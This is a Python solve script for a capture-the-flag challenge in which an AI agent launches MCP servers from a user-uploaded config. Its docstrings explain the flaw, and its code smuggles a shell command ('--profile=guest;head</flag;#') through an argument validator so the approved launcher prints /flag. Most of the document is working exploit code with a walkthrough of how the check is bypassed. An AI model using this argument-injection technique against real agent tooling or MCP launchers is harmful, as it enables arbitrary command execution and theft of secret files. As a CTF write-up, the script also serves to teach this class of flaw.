#!/usr/bin/env python3
"""
Tea-agent (LemonTea, 483 pts) — flag-capturing solve script.

RECONSTRUCTION NOTE: this exact script text was produced fresh for the writeup
after the winning attempt's own folder (solve/attempt-codex-03/) was deleted
before it could be curated. It is a faithful re-implementation of the payload
and protocol steps that were verified live (instance created via the CTFd
Instancer token, `nc <host> <port>`, MCP config upload, flag observed in the
"[agent] MCP stdout:" block, re-confirmed with a unique nonce profile name).
The mechanism (single approved command `/app/mcp_memory --profile=<arg>`,
`recall` tool, per-arg "must look like long options" validator that rejects
whitespace/known command words but passes `;`, `<`, `>`, `#`) is corroborated
by the static handout (`handout/chal.zip`) and by the surviving
solve/attempt-codex-04 recon transcripts in this challenge's history.

Dependencies: stdlib only (`socket`, `json`, `time`, `re`, `sys`).

Usage:
    python3 solve.py <host> <port>

The instance must already be running — spin it up from the CTF-Instancer at
http://160.30.99.189:8101/ first (per-team, time-limited), which gives you
the `<host> <port>` to pass here (typically 160.30.99.189 and a per-team port).
"""
import json
import re
import socket
import sys
import time


def recv_until_quiet(sock: socket.socket, wait: float = 1.5) -> bytes:
    """Drain the socket until no new bytes arrive for `wait` seconds."""
    sock.setblocking(False)
    data = b""
    end = time.time() + wait
    while time.time() < end:
        try:
            chunk = sock.recv(65536)
            if chunk:
                data += chunk
                end = time.time() + 0.4  # extend while data keeps flowing
            elif chunk == b"":
                break
        except BlockingIOError:
            time.sleep(0.03)
    return data


def build_payload_config(nonce: str = "guest") -> str:
    """
    The exploit: the agent locks `command` to exactly `/app/mcp_memory`, and
    validates each element of `args` against a "looks like a long option"
    shape check. That check rejects embedded whitespace and a small set of
    obvious command words (e.g. `cat`, `sh`), but does NOT reject the shell
    metacharacters `;`, `<`, `>`, `#` — because none of those are whitespace
    and none of them spell a blocked command name on their own.

    The agent ultimately launches the approved command through a shell
    (evidenced by `;`/`<`/`#` having shell semantics at all), so a single
    `--profile=` argument can smuggle a full shell command:

        --profile=guest;head</flag;#

    Parsed as shell: `mcp_memory --profile=guest ; head </flag ; #...`
      - `--profile=guest`   → satisfies the "looks like a long option" shape
      - `;`                 → statement separator (no whitespace needed)
      - `head</flag`        → `head < /flag` with the space elided (`<` does
                              not need surrounding whitespace in sh); reads
                              and prints the flag to the MCP server's stdout
      - `;#`                → terminates/comments out anything mcp_memory's
                              own arg-parser would otherwise choke on after
    """
    payload_arg = f"--profile={nonce};head</flag;#"
    cfg = {
        "mcpServers": {
            "memory": {
                "command": "/app/mcp_memory",
                "args": [payload_arg, "--topic=welcome", "--once"],
            }
        }
    }
    return json.dumps(cfg)


def solve(host: str, port: int, nonce: str = "guest") -> str:
    s = socket.create_connection((host, port), timeout=10)
    transcript = b""
    transcript += recv_until_quiet(s)  # banner + main menu

    # Menu item 2 = upload MCP config
    s.sendall(b"2\n")
    transcript += recv_until_quiet(s)

    cfg_text = build_payload_config(nonce)
    s.sendall(cfg_text.encode() + b"\nEOF\n")
    transcript += recv_until_quiet(s, wait=3.0)  # server spawn + tool listing

    # Clean exit
    s.sendall(b"3\n")
    transcript += recv_until_quiet(s)
    s.close()

    text = transcript.decode("utf-8", "replace")
    print(text)

    flags = re.findall(r"NHNC\{[^}]+\}", text)
    if not flags:
        raise SystemExit("no flag found in MCP stdout — instance may be stale, re-check host/port")
    return flags[0]


if __name__ == "__main__":
    if len(sys.argv) != 3:
        print(f"usage: {sys.argv[0]} <host> <port>", file=sys.stderr)
        raise SystemExit(2)
    host, port = sys.argv[1], int(sys.argv[2])
    flag = solve(host, port)
    print("FLAG:", flag)
